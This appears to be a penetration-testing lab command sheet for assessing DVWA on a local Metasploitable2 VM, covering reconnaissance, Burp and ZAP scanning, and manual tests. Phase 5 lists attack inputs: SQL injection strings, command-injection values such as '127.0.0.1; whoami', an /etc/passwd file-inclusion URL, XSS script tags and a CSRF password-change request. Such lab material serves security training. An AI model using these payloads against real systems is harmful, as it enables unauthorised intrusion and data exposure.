#!/bin/env bash
# Web Application Security Assessment - Command Reference
# This is a reference sheet. Run commands individually as needed —
# do not run this entire file as an unattended script.
# Testing is limited to the local lab (Kali Linux + Metasploitable2 in VirtualBox).

# PHASE 1 - Environment preparation

# Confirm current user
whoami

# View network interfaces (confirm host-only adapter IP)
ip a

# Confirm target reachability (Metasploitable2 / DVWA)
ping -c 4 192.168.56.102

# Discover hosts on the host-only network (optional, if target IP unknown)
netdiscover -r 192.168.56.0/24


# PHASE 2 - Reconnaissance

# Identify web technologies in use
whatweb http://192.168.56.102/dvwa/

# Inspect HTTP response headers
curl -I http://192.168.56.102/dvwa/

# Nmap service/version scan with default scripts
nmap -sV -sC 192.168.56.102

# Nmap HTTP enumeration script (titles, methods, interesting paths)
nmap --script http-enum -p 80 192.168.56.102

# Directory/file brute-forcing
gobuster dir -u http://192.168.56.102/dvwa/ -w /usr/share/wordlists/dirb/common.txt

# Manual checks for exposed files
curl http://192.168.56.102/dvwa/robots.txt
curl http://192.168.56.102/dvwa/config/
curl http://192.168.56.102/dvwa/docs/


# PHASE 3 - Proxy interception and mapping (Burp Suite)

# Launch Burp Suite (listener configured on 127.0.0.1:8080)
burpsuite &

# Firefox manual proxy set to 127.0.0.1:8080 (configured via Settings > Network Settings)
# Scope restricted to: http://192.168.56.102/dvwa
# Login POST request captured in HTTP history for module mapping


# PHASE 4 - Automated scanning (OWASP ZAP)

# Launch ZAP (listener configured on port 8081)
zaproxy &

# Context scoped to: http://192.168.56.102/dvwa.*
# Logout page excluded from scope
# Spider run, followed by Active Scan
# Result: 30 alerts (2 High, 9 Medium, 10 Low, 9 Info)


# PHASE 5 - Manual module testing (DVWA, Low security)

# --- SQL Injection ---
# Payload submitted in User ID field:
#   ' OR '1'='1

# --- SQL Injection (Blind) ---
# Payload submitted in User ID field (time-based):
#   1' AND SLEEP(5)-- -

# --- Command Execution ---
# Payload submitted in ping field:
#   127.0.0.1; whoami
#   127.0.0.1 && id

# --- File Inclusion (LFI) ---
# URL tested directly:
#   http://192.168.56.102/dvwa/vulnerabilities/fi/?page=/etc/passwd

# --- XSS Stored ---
# Payload submitted in guestbook Message field:
#   <script>alert(1)</script>

# --- XSS Reflected ---
# Payload submitted in name parameter:
#   <script>alert('XSS')</script>

# --- CSRF ---
# Manual baseline request (password change, Low security, no token required):
#   http://192.168.56.102/dvwa/vulnerabilities/csrf/?password_new=hacked123&password_conf=hacked123&Change=Change

# Proof-of-concept file created locally:
nano csrf_poc.html
# (content: auto-submitting HTML form targeting the CSRF endpoint above)

# Confirm file location
pwd

# Open PoC in browser while authenticated to DVWA:
#   file:///home/kali/csrf_poc.html

# Reset password back to default after testing:
#   http://192.168.56.102/dvwa/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change


# PHASE 6 - Clean-up

# Reset DVWA database/state via Setup > Create / Reset Database (manual, via browser)
# Confirm admin password reset to default ("password") before ending session